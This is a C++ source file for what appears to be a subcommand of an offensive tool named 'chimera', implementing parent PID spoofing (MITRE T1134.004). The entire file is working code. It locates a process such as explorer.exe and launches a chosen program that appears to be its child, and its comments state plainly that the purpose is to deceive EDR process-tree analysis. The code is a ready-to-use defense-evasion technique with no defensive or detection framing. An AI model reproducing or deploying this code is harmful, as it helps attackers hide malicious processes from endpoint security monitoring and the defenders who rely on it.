// Parent PID Spoofing — MITRE T1134.004
//
// Use UpdateProcThreadAttribute with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS to
// set a chosen parent PID when creating a new process. EDR process-tree
// analysis sees the child as descending from the spoofed parent (commonly
// explorer.exe, svchost.exe, or lsass.exe), not from our tool.
//
// Requires: handle with PROCESS_CREATE_PROCESS to the chosen parent. For
// legitimate parents like explorer.exe running as the same user, this is
// usually available.

#include "common.h"
#include <tlhelp32.h>
#include <cstring>
#include <string>

static DWORD find_pid_by_name(const char* name) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    PROCESSENTRY32 pe = { sizeof(pe) };
    DWORD pid = 0;
    if (Process32First(snap, &pe)) {
        do {
            char exe[MAX_PATH] = {};
            size_t i = 0;
            for (; i < sizeof(exe) - 1 && pe.szExeFile[i]; ++i) {
                exe[i] = static_cast<char>(pe.szExeFile[i]);
            }
            if (_stricmp(exe, name) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

int cmd_ppid(int argc, char** argv) {
    const char* parent_name = "explorer.exe";
    const char* child_path  = nullptr;

    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--parent") == 0 && i + 1 < argc) parent_name = argv[++i];
        else if (std::strcmp(argv[i], "--child") == 0 && i + 1 < argc) child_path = argv[++i];
        else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera ppid --parent <exe_name> --child <exe_path>\n");
            printf("  --parent  process name to spoof as parent (default: explorer.exe)\n");
            printf("  --child   path to child process to launch\n");
            return 0;
        }
    }
    if (!child_path) { ch_err("--child required"); return 1; }

    DWORD parent_pid = find_pid_by_name(parent_name);
    if (!parent_pid) { ch_err("Parent process not found: %s", parent_name); return 1; }
    ch_info("Spoofing parent: %s (PID %lu)", parent_name, parent_pid);

    HANDLE hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, parent_pid);
    if (!hParent) {
        ch_err("OpenProcess PROCESS_CREATE_PROCESS failed: 0x%lX", GetLastError());
        ch_warn("Parent process runs under a different user or with integrity you cannot match.");
        return 1;
    }

    SIZE_T attr_size = 0;
    InitializeProcThreadAttributeList(nullptr, 1, 0, &attr_size);

    auto attrList = reinterpret_cast<LPPROC_THREAD_ATTRIBUTE_LIST>(
        HeapAlloc(GetProcessHeap(), 0, attr_size));
    if (!attrList) { ch_err("HeapAlloc failed"); return 1; }

    if (!InitializeProcThreadAttributeList(attrList, 1, 0, &attr_size)) {
        ch_err("InitializeProcThreadAttributeList failed"); return 1;
    }

    if (!UpdateProcThreadAttribute(attrList, 0,
                                    PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                    &hParent, sizeof(HANDLE), nullptr, nullptr)) {
        ch_err("UpdateProcThreadAttribute failed: 0x%lX", GetLastError());
        return 1;
    }

    STARTUPINFOEXA si = {};
    si.StartupInfo.cb = sizeof(si);
    si.lpAttributeList = attrList;
    PROCESS_INFORMATION pi = {};

    if (!CreateProcessA(child_path, nullptr, nullptr, nullptr, FALSE,
                        EXTENDED_STARTUPINFO_PRESENT | CREATE_NEW_CONSOLE,
                        nullptr, nullptr,
                        reinterpret_cast<LPSTARTUPINFOA>(&si), &pi)) {
        ch_err("CreateProcess failed: 0x%lX", GetLastError());
        return 1;
    }

    ch_ok("Child PID %lu created. EDR sees parent = PID %lu (%s).",
          pi.dwProcessId, parent_pid, parent_name);

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    CloseHandle(hParent);
    DeleteProcThreadAttributeList(attrList);
    HeapFree(GetProcessHeap(), 0, attrList);
    return 0;
}
